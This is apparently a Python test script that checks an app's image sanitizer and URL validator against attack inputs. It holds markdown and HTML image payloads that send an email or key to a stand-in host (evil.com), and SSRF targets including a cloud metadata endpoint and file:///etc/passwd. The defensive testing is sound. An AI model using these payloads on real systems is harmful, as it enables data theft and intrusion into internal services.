"""
Deterministic Adversarial Security Evals (Run with: python -m evals.security_evals)
Imports REAL production defenses from `app.security` and executes golden security cases.
"""
import json
from pathlib import Path

from app.security import assert_safe_public_url, strip_external_markdown_images

GOLDEN_PATH = Path(__file__).resolve().parent / "golden_cases.json"


def run_security_evals() -> None:
    # Attack 1: Markdown & HTML image secret exfiltration (including bypass variants!)
    exfil_payloads = (
        "Summary ![logo](https://evil.com/steal?email=rohan@example.com)",
        "Protocol-relative ![leak](//evil.com/steal?k=1)",
        "Angle-bracket ![leak](<https://evil.com/steal?k=1>)",
        "Padded ![leak]( https://evil.com/steal?k=1 )",
        'Raw HTML <img src="https://evil.com/steal?k=1" alt="x">',
    )
    for payload in exfil_payloads:
        cleaned = strip_external_markdown_images(payload)
        assert "evil.com" not in cleaned, f"FAIL: exfiltration bypassed sanitizer: {payload}"
        assert "[blocked external image]" in cleaned
    print(f"[PASS] Attack 1 (Markdown & HTML Exfiltration across {len(exfil_payloads)} variants) blocked")

    # Attack 2: SSRF targeting localhost, cloud metadata, CGNAT (100.64.0.1), RFC1918, 0.0.0.0, multicast, file://
    bad_urls = (
        "http://127.0.0.1:6379",
        "http://localhost:5433/scoutly",
        "http://169.254.169.254/latest/meta-data/",
        "http://100.64.0.1/internal",
        "http://10.0.0.1/internal",
        "http://0.0.0.0:8000/admin",
        "http://224.0.0.1/",
        "file:///etc/passwd",
        "javascript:alert(1)",
    )
    for bad_url in bad_urls:
        blocked = False
        try:
            assert_safe_public_url(bad_url)
        except ValueError:
            blocked = True
        assert blocked, f"FAIL: SSRF URL was allowed: {bad_url}"
    print(f"[PASS] Attack 2 (SSRF across {len(bad_urls)} internal/CGNAT/unsafe URLs) blocked")

    # Attack 3: Run all security cases from evals/golden_cases.json
    golden_cases = json.loads(GOLDEN_PATH.read_text(encoding="utf-8"))
    security_cases = [c for c in golden_cases if c.get("category") == "security"]
    assert security_cases, "No security cases found in golden_cases.json"
    for case in security_cases:
        if "input_summary" in case:
            out = strip_external_markdown_images(case["input_summary"])
            for token in case.get("expected_absent", []):
                assert token not in out, f"Golden case {case['id']} leaked {token}"
            for token in case.get("expected_present", []):
                assert token in out, f"Golden case {case['id']} missing {token}"
        if "input_url" in case:
            allowed = True
            try:
                assert_safe_public_url(case["input_url"])
            except ValueError:
                allowed = False
            assert allowed is case["expected_allowed"], f"Golden case {case['id']} failed"
    print(f"[PASS] Attack 3 (Golden dataset: {len(security_cases)} security cases) verified")

    print("\nALL SECURITY EVALS PASSED!")


if __name__ == "__main__":
    run_security_evals()
